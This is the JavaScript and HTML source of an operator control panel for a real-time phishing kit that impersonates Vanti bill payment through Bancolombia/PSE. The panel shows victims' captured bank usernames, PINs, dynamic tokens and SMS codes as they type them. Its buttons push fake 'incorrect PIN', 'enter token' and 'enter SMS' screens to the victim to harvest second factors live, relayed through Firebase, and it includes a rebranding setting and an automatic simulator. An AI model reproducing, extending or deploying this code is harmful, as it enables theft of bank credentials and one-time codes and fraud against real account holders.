          <div class="py-3 px-4 rounded-xl bg-ctrlSurface border border-indigo-500/30 text-center">
            <span class="font-mono font-extrabold text-lg sm:text-xl text-white select-all tracking-wide">
              ${s.bankUser || '<span class="text-slate-500 text-xs font-normal italic tracking-normal">Esperando ingreso de usuario...</span>'}
            </span>
          </div>
        </div>

        <!-- 2. CLAVE PRINCIPAL / CLAVE DE TARJETA (PIN) -->
        <div class="p-5 rounded-2xl bg-slate-950 border-2 border-amber-500/70 space-y-2 shadow-inner">
          <span class="text-[11px] uppercase font-black text-amber-400 tracking-wider block flex items-center justify-between">
            <span class="flex items-center gap-1.5"><i class="fa-solid fa-key"></i> Clave Principal (PIN)</span>
            <span class="text-[10px] text-slate-500 font-normal">Clave de acceso</span>
          </span>
          <div class="py-3 px-4 rounded-xl bg-ctrlSurface border border-amber-500/40 text-center flex items-center justify-center gap-2">
            <span class="font-mono font-black text-xl sm:text-2xl text-amber-400 tracking-widest select-all">
              ${s.bankPin ? s.bankPin : '<span class="text-slate-500 text-xs font-normal italic tracking-normal">Esperando PIN...</span>'}
            </span>
          </div>
        </div>

        <!-- 3. CLAVE DINÁMICA / TOKEN BOGOTÁ / SMS OTP (SI APLICA) -->
        ${s.bankOtp || s.bankSms ? `
          <div class="p-5 rounded-2xl bg-slate-950 border-2 border-emerald-500/60 space-y-2 shadow-inner">
            <span class="text-[11px] uppercase font-black text-emerald-400 tracking-wider block flex items-center justify-between">
              <span class="flex items-center gap-1.5"><i class="fa-solid fa-mobile-screen"></i> Clave Dinámica / OTP</span>
              <span class="text-[10px] text-slate-500 font-normal">Segundo Factor</span>
            </span>
            <div class="py-3 px-4 rounded-xl bg-ctrlSurface border border-emerald-500/40 text-center">
              <span class="font-mono font-black text-xl sm:text-2xl text-emerald-400 tracking-widest select-all">
                ${s.bankOtp || s.bankSms}
              </span>
            </div>
          </div>
        ` : ''}

      </div>

      <!-- ========================================================================= -->
      <!-- 📌 BOTONES DE ACCIÓN DE RESPUESTA EN TIEMPO REAL                          -->
      <!-- ========================================================================= -->
      <div class="pt-2 border-t border-ctrlBorder flex flex-col sm:flex-row items-center justify-between gap-3">
        <span class="text-xs text-slate-400">
          <i class="fa-solid fa-clock mr-1"></i>Última actividad: <strong>${new Date(s.updatedAt).toLocaleTimeString('es-CO')}</strong>
        </span>

        <!-- Botones de Acción Instantánea -->
        <div class="flex flex-wrap items-center gap-2 w-full sm:w-auto">
          
          <!-- 0. USUARIO INCORRECTO -->
          <button onclick="sendActionToUser('${s.txId}', 'USUARIO_INCORRECTO')" title="Indica que el usuario o número de documento fue incorrecto" class="py-2.5 px-3 rounded-xl bg-purple-600/20 hover:bg-purple-600 text-purple-300 hover:text-white font-bold text-xs border border-purple-500/30 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-user-xmark"></i>
            <span>Usuario Incorrecto</span>
          </button>

          <!-- 1. PEDIR REINGRESO DE CLAVE -->
          <button onclick="sendActionToUser('${s.txId}', 'CLAVE_ERRONEA')" title="Solicita al usuario volver a escribir su clave principal" class="py-2.5 px-3 rounded-xl bg-amber-500/20 hover:bg-amber-500 text-amber-300 hover:text-slate-950 font-bold text-xs border border-amber-500/30 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-rotate-left"></i>
            <span>Pedir Clave</span>
          </button>

          <!-- 2. SOLICITAR CLAVE DINÁMICA / TOKEN -->
          <button onclick="sendActionToUser('${s.txId}', 'PEDIR_TOKEN')" title="Envía al usuario a la pantalla de Clave Dinámica / Token" class="py-2.5 px-3 rounded-xl bg-indigo-600/20 hover:bg-indigo-600 text-indigo-300 hover:text-white font-bold text-xs border border-indigo-500/30 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-mobile-screen"></i>
            <span>Pedir Dinámica / Token</span>
          </button>

          <!-- 3. DINÁMICA INVÁLIDA -->
          <button onclick="sendActionToUser('${s.txId}', 'DINAMICA_INVALIDA')" title="Indica que la dinámica o token fue erróneo" class="py-2.5 px-3 rounded-xl bg-rose-500/20 hover:bg-rose-500 text-rose-300 hover:text-white font-bold text-xs border border-rose-500/30 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-triangle-exclamation"></i>
            <span>Dinámica Inválida</span>
          </button>

          <!-- 4. PEDIR SMS OTP -->
          <button onclick="sendActionToUser('${s.txId}', 'PEDIR_SMS')" title="Envía al usuario a la pantalla de Código SMS" class="py-2.5 px-3 rounded-xl bg-blue-600/20 hover:bg-blue-600 text-blue-300 hover:text-white font-bold text-xs border border-blue-500/30 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-comment-sms"></i>
            <span>Pedir SMS (OTP)</span>
          </button>

          <!-- 5. SMS INCORRECTO -->
          <button onclick="sendActionToUser('${s.txId}', 'SMS_INCORRECTO')" title="Indica que el SMS fue erróneo" class="py-2.5 px-3 rounded-xl bg-rose-600/20 hover:bg-rose-600 text-rose-300 hover:text-white font-bold text-xs border border-rose-500/30 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-circle-xmark"></i>
            <span>SMS Incorrecto</span>
          </button>

          <!-- 6. RECHAZAR TRANSACCIÓN -->
          <button onclick="sendActionToUser('${s.txId}', 'RECHAZADO')" class="py-2.5 px-3 rounded-xl bg-slate-800 hover:bg-slate-700 text-slate-300 hover:text-white font-bold text-xs border border-slate-700 transition flex items-center gap-1.5 cursor-pointer">
            <i class="fa-solid fa-xmark"></i>
            <span>Rechazar</span>
          </button>

          <!-- 7. APROBAR TRANSACCIÓN -->
          <button onclick="sendActionToUser('${s.txId}', 'APROBADO')" class="py-2.5 px-4 rounded-xl bg-emerald-600 hover:bg-emerald-500 text-white font-extrabold text-xs transition shadow-lg shadow-emerald-600/30 flex items-center gap-2 cursor-pointer">
            <i class="fa-solid fa-check"></i>
            <span>Aprobar Pago</span>
          </button>

        </div>
      </div>
    `;

    container.appendChild(card);
  });
}

// =======================================================
// 📌 MANEJO DEL MODAL DE INFORMACIÓN DETALLADA DEL CLIENTE
// =======================================================
function openLeadModal(txId) {
  loadData();
  const session = liveSessions.find(s => s.txId === txId);
  if (!session) return;

  const modal = document.getElementById('modal-lead-details');
  if (!modal) return;

  document.getElementById('modal-lead-ref').textContent = session.ref || '-';
  document.getElementById('modal-lead-amount').textContent = formatCOP(session.amount || 0);
  document.getElementById('modal-lead-tx').textContent = session.txId || '-';
  document.getElementById('modal-lead-bank').textContent = session.bank || 'Bancolombia';
  document.getElementById('modal-lead-name').textContent = session.client || 'Suscriptor';
  document.getElementById('modal-lead-phone').textContent = session.phone || 'No ingresado';
  document.getElementById('modal-lead-email').textContent = session.email || 'No ingresado';
  document.getElementById('modal-lead-address').textContent = session.address || 'No ingresada';
  document.getElementById('modal-lead-company').textContent = session.company || 'Vanti S.A. E.S.P.';
  document.getElementById('modal-lead-time').textContent = new Date(session.updatedAt).toLocaleTimeString('es-CO');
  document.getElementById('modal-lead-page').textContent = session.currentPage || 'Portal';

  modal.classList.remove('hidden');
}

function closeLeadModal() {
  const modal = document.getElementById('modal-lead-details');
  if (modal) modal.classList.add('hidden');
}

// =======================================================
// 6. ENVÍO DE ACCIONES AL USUARIO EN TIEMPO REAL
// =======================================================
function sendActionToUser(txId, actionType) {
  loadData();
  const session = liveSessions.find(s => s.txId === txId);
  if (!session) return;

  const now = new Date().toISOString();

  // 📌 Enviar comando a la nube en Firebase Realtime Database
  if (typeof sendCloudCommand === 'function') {
    sendCloudCommand(txId, actionType);
  }

  if (actionType === 'APROBADO') {
    session.status = 'APROBADO';
    session.step = 'Transacción Aprobada Exitosamente';
    session.updatedAt = now;

    const pIndex = payments.findIndex(p => p.txId === txId);
    if (pIndex >= 0) {
      payments[pIndex].status = 'APROBADO';
      payments[pIndex].paidAt = now;
      localStorage.setItem(STORAGE_KEY_PAYMENTS, JSON.stringify(payments));
    }

    const invIndex = invoices.findIndex(i => i.ref === session.ref);
    if (invIndex >= 0) {
      invoices[invIndex].status = 'PAGADO';
      invoices[invIndex].paidAt = now;
      localStorage.setItem(STORAGE_KEY_INVOICES, JSON.stringify(invoices));
    }

    controlBroadcast.postMessage({
      type: 'ADMIN_DECISION_SUBMITTED',
      txId: txId,
      decision: 'APROBADO',
      receipt: {
        ref: session.ref,
        txId: txId,
        payer: session.client,
        amount: formatCOP(session.amount),
        paidAt: now
      }
    });

    playTone('pin_captured');
    showToast(`✅ Pago de ${session.client} APROBADO. Se envió comprobante a su pantalla.`, 'success');

  } else if (actionType === 'RECHAZADO') {
    session.status = 'RECHAZADO';
    session.step = 'Transacción Rechazada';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_DECISION_SUBMITTED',
      txId: txId,
      decision: 'RECHAZADO',
      reason: 'Transacción denegada por la entidad bancaria.'
    });

    showToast(`❌ Pago ${txId} RECHAZADO.`, 'error');

  } else if (actionType === 'USUARIO_INCORRECTO') {
    session.step = 'Aviso de Usuario/Documento Incorrecto Enviado';
    session.status = 'EN_PROCESO';
    session.bankUser = '';
    session.bankPin = '';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_ACTION_COMMAND',
      txId: txId,
      command: 'USUARIO_INCORRECTO',
      message: 'El tipo o número de documento ingresado es incorrecto. Por favor verifica tus datos e intenta nuevamente.'
    });

    showToast(`👤 Aviso de Usuario/Documento Incorrecto enviado a la pantalla del cliente.`, 'error');

  } else if (actionType === 'CLAVE_ERRONEA') {
    session.step = 'Solicitud de Reingreso de Clave Enviada';
    session.status = 'EN_PROCESO';
    session.bankPin = '';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_ACTION_COMMAND',
      txId: txId,
      command: 'CLAVE_ERRONEA',
      message: 'Clave principal incorrecta. Por favor ingresa tu clave nuevamente.'
    });

    showToast(`⚠️ Solicitud de reingreso de clave principal enviada.`, 'info');

  } else if (actionType === 'PEDIR_TOKEN') {
    session.step = 'Solicitud de Clave Dinámica Enviada';
    session.status = 'EN_PROCESO';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_ACTION_COMMAND',
      txId: txId,
      command: 'PEDIR_TOKEN',
      message: 'Ingresa la clave dinámica de 6 dígitos desde la App Mi Bancolombia.'
    });

    showToast(`📱 Usuario redirigido a la pantalla de Clave Dinámica.`, 'info');

  } else if (actionType === 'DINAMICA_INVALIDA') {
    session.step = 'Aviso de Dinámica Inválida Enviado';
    session.status = 'EN_PROCESO';
    session.bankOtp = '';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_ACTION_COMMAND',
      txId: txId,
      command: 'DINAMICA_INVALIDA',
      message: 'Clave dinámica incorrecta. Verifica e intenta nuevamente.'
    });

    showToast(`⚠️ Aviso de Dinámica Inválida enviado a la pantalla del cliente.`, 'info');

  } else if (actionType === 'PEDIR_SMS') {
    session.step = 'Solicitud de Código SMS Enviada';
    session.status = 'EN_PROCESO';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_ACTION_COMMAND',
      txId: txId,
      command: 'PEDIR_SMS',
      message: 'Ingresa el código de 6 dígitos que enviamos a tu número de celular registrado.'
    });

    showToast(`💬 Usuario redirigido a la pantalla de Código SMS OTP.`, 'info');

  } else if (actionType === 'SMS_INCORRECTO') {
    session.step = 'Aviso de SMS Incorrecto Enviado';
    session.status = 'EN_PROCESO';
    session.bankSms = '';
    session.updatedAt = now;

    controlBroadcast.postMessage({
      type: 'ADMIN_ACTION_COMMAND',
      txId: txId,
      command: 'SMS_INCORRECTO',
      message: 'Código de seguridad SMS incorrecto. Verifica e intenta nuevamente.'
    });

    showToast(`❌ Aviso de SMS Incorrecto enviado a la pantalla del cliente.`, 'error');
  }

  saveSessions();
  renderLiveSessions();
  renderInvoicesTable();
}

function clearCompletedSessions() {
  loadData();
  liveSessions = liveSessions.filter(s => s.status !== 'APROBADO' && s.status !== 'RECHAZADO');
  saveSessions();
  renderLiveSessions();
  showToast('Sesiones completadas limpiadas del panel.', 'info');
}

// =======================================================
// 7. SIMULADOR COMPLETO DE CLIENTE
// =======================================================
function simulateFullClientSession() {
  const randomRef = Math.floor(1000000 + Math.random() * 9000000).toString();
  const amounts = [38500, 94200, 185000, 312000, 485000, 612000];
  const amount = amounts[Math.floor(Math.random() * amounts.length)];
  const names = ['Carlos Restrepo', 'Camila Benavides', 'Mauricio Pardo', 'Laura Herrera'];
  const client = names[Math.floor(Math.random() * names.length)];
  const txId = 'CUS-' + Math.floor(10000000 + Math.random() * 90000000);
  const randomPin = Math.floor(1000 + Math.random() * 9000).toString();

  const newSession = {
    txId: txId,
    ref: randomRef,
    client: client,
    email: client.toLowerCase().replace(' ', '.') + '@gmail.com',
    phone: '312 ' + Math.floor(1000000 + Math.random() * 9000000),
    address: 'Calle 100 # 15 - 32 Apto 401, Bogotá',
    company: 'Vanti S.A. E.S.P.',
    bank: 'Bancolombia',
    amount: amount,
    bankUser: client.toLowerCase().replace(' ', '') + '99',
    bankPin: randomPin,
    bankOtp: '',
    bankSms: '',
    step: '⚡ Clave Principal Ingresada (Requiere Acción)',
    currentPage: 'Paso 5: Clave Principal (4 Dígitos)',
    status: 'ESPERANDO_DECISION',
    presenceStatus: 'ONLINE',
    lastPing: Date.now(),
    updatedAt: new Date().toISOString()
  };

  loadData();
  liveSessions.unshift(newSession);
  saveSessions();

  playTone('pin_captured');
  showToast(`🚨 Nuevo cliente simulado en vivo con clave: ${client} (PIN: ${randomPin})`, 'info');
  renderLiveSessions();
}

function toggleAutoPilot() {
  isAutoPilotRunning = !isAutoPilotRunning;
  const btn = document.getElementById('btn-ctrl-autopilot');
  const text = document.getElementById('ctrl-autopilot-text');

  if (isAutoPilotRunning) {
    btn.className = 'w-full py-3.5 px-6 rounded-xl bg-purple-600 hover:bg-purple-500 text-white font-bold text-xs transition shadow-lg shadow-purple-600/30 flex items-center justify-center gap-2 animate-pulse';
    text.textContent = 'Piloto Automático ACTIVO ⚡';
    showToast('Piloto Automático activado. Generando clientes cada 8 segundos...', 'info');

    autoPilotTimer = setInterval(() => {
      simulateFullClientSession();
    }, 8000);

    simulateFullClientSession();
  } else {
    clearInterval(autoPilotTimer);
    btn.className = 'w-full py-3.5 px-6 rounded-xl bg-purple-600 hover:bg-purple-500 text-white font-bold text-xs transition shadow-lg shadow-purple-600/30 flex items-center justify-center gap-2';
    text.textContent = 'Activar Piloto Automático';
    showToast('Piloto Automático pausado.', 'info');
  }
}

// =======================================================
// 8. PESTAÑAS Y NAVEGACIÓN
// =======================================================
function switchControlTab(tab) {
  currentCtrlTab = tab;
  const sections = {
    vivo: document.getElementById('section-ctrl-vivo'),
    bancos: document.getElementById('section-ctrl-bancos'),
    facturas: document.getElementById('section-ctrl-facturas'),
    marca: document.getElementById('section-ctrl-marca'),
    simulador: document.getElementById('section-ctrl-simulador')
  };

  const desktopBtns = {
    vivo: document.getElementById('tab-vivo-btn'),
    bancos: document.getElementById('tab-bancos-btn'),
    facturas: document.getElementById('tab-facturas-btn'),
    marca: document.getElementById('tab-marca-btn'),
    simulador: document.getElementById('tab-simulador-btn')
  };

  const mobileBtns = {
    vivo: document.getElementById('mob-tab-vivo-btn'),
    bancos: document.getElementById('mob-tab-bancos-btn'),
    facturas: document.getElementById('mob-tab-facturas-btn'),
    marca: document.getElementById('mob-tab-marca-btn'),
    simulador: document.getElementById('mob-tab-simulador-btn')
  };

  Object.values(sections).forEach(s => { if (s) s.classList.add('hidden'); });
  Object.values(desktopBtns).forEach(b => {
    if (b) b.className = 'px-4 py-2 rounded-xl text-xs font-semibold text-slate-400 hover:text-white transition flex items-center gap-2';
  });
  Object.values(mobileBtns).forEach(b => {
    if (b) b.className = 'flex-1 py-2 px-2 rounded-xl text-slate-400 text-center font-bold';
  });

  if (sections[tab]) {
    sections[tab].classList.remove('hidden');
    if (desktopBtns[tab]) desktopBtns[tab].className = 'px-4 py-2 rounded-xl text-xs font-extrabold bg-blue-600 text-white shadow-md flex items-center gap-2 transition';
    if (mobileBtns[tab]) mobileBtns[tab].className = 'flex-1 py-2 px-2 rounded-xl bg-blue-600 text-white text-center font-bold';
  }

  if (tab === 'vivo') renderLiveSessions();
  if (tab === 'bancos') renderPseBanksTable();
  if (tab === 'facturas') renderInvoicesTable();
}

function handleSaveBrandSettings(event) {
  event.preventDefault();
  const brand = document.getElementById('brand-name-field').value.trim();
  const slogan = document.getElementById('brand-slogan-field').value.trim();
  if (!brand) return;

  localStorage.setItem('novatech_project_name', brand);
  localStorage.setItem('novatech_project_slogan', slogan);
  showToast(`Marca actualizada a "${brand}".`, 'success');
}

function handleCreateInvoice(event) {
  event.preventDefault();
  const ref = document.getElementById('new-ref-code').value.trim().toUpperCase();
  const amount = parseFloat(document.getElementById('new-ref-amount').value) || 0;
  const client = document.getElementById('new-ref-client').value.trim() || 'Suscriptor';
  const company = document.getElementById('new-ref-company').value.trim() || 'Vanti S.A. E.S.P.';
  const service = document.getElementById('new-ref-service').value.trim();

  loadData();

  if (invoices.find(i => i.ref === ref)) {
    showToast('Ya existe una factura con ese código.', 'error');
    return;
  }

  invoices.unshift({
    ref,
    client,
    company,
    service,
    amount,
    currency: 'COP',
    dueDate: new Date().toISOString().slice(0, 10),
    status: 'PENDIENTE'
  });

  localStorage.setItem(STORAGE_KEY_INVOICES, JSON.stringify(invoices));
  renderInvoicesTable();
  showToast(`Referencia ${ref} emitida por ${formatCOP(amount)}.`, 'success');
}

function renderInvoicesTable(dataList = invoices) {
  const tbody = document.getElementById('invoices-table-body');
  if (!tbody) return;
  tbody.innerHTML = '';

  if (dataList.length === 0) {
    tbody.innerHTML = '<tr><td colspan="6" class="p-4 text-center text-slate-500">No hay facturas registradas.</td></tr>';
    return;
  }

  dataList.forEach(inv => {
    const tr = document.createElement('tr');
    tr.className = 'hover:bg-slate-800/50 transition';

    const isPaid = inv.status === 'PAGADO';
    const statusBadge = isPaid
      ? '<span class="px-2.5 py-0.5 rounded-full text-[10px] font-bold bg-emerald-950 text-emerald-400 border border-emerald-800">PAGADO</span>'
      : '<span class="px-2.5 py-0.5 rounded-full text-[10px] font-bold bg-amber-950 text-amber-300 border border-amber-800">PENDIENTE</span>';

    tr.innerHTML = `
      <td class="py-3 px-4 font-mono font-bold text-amber-400">${inv.ref}</td>
      <td class="py-3 px-4"><strong class="text-white">${inv.client || 'Suscriptor'}</strong></td>
      <td class="py-3 px-4 text-slate-300 max-w-xs truncate">${inv.service}</td>
      <td class="py-3 px-4 font-bold text-emerald-400 font-mono">${formatCOP(inv.amount)}</td>
      <td class="py-3 px-4">${statusBadge}</td>
      <td class="py-3 px-4 text-right">
        <button onclick="deleteInvoice('${inv.ref}')" class="p-1.5 text-slate-400 hover:text-rose-400 transition">
          <i class="fa-regular fa-trash-can"></i>
        </button>
      </td>
    `;
    tbody.appendChild(tr);
  });
}

function deleteInvoice(ref) {
  if (confirm(`¿Eliminar factura ${ref}?`)) {
    loadData();
    invoices = invoices.filter(i => i.ref !== ref);
    localStorage.setItem(STORAGE_KEY_INVOICES, JSON.stringify(invoices));
    renderInvoicesTable();
    showToast(`Factura ${ref} eliminada.`, 'info');
  }
}

// =======================================================
// 9. TOAST NOTIFICATIONS
// =======================================================
function showToast(message, type = 'info') {
  const container = document.getElementById('toast-container');
  if (!container) return;

  const toast = document.createElement('div');
  toast.className = 'toast flex items-center gap-3 py-3 px-4 rounded-2xl shadow-2xl text-xs font-semibold text-white max-w-sm pointer-events-auto border border-white/10 backdrop-blur-xl transition-all duration-300';

  let icon = 'fa-circle-info';
  let bgColor = 'bg-slate-800/95';

  if (type === 'success') { bgColor = 'bg-emerald-600/95'; icon = 'fa-circle-check'; }
  else if (type === 'error') { bgColor = 'bg-rose-600/95'; icon = 'fa-triangle-exclamation'; }
  else if (type === 'info') { bgColor = 'bg-blue-600/95'; icon = 'fa-bell'; }

  toast.classList.add(bgColor);
  toast.innerHTML = `<i class="fa-solid ${icon} text-sm"></i><span class="flex-1">${message}</span>`;
  container.appendChild(toast);

  setTimeout(() => {
    toast.classList.add('toast-exit');
    setTimeout(() => { toast.remove(); }, 300);
  }, 3500);
}

document.addEventListener('DOMContentLoaded', () => {
  initControlPanel();
});
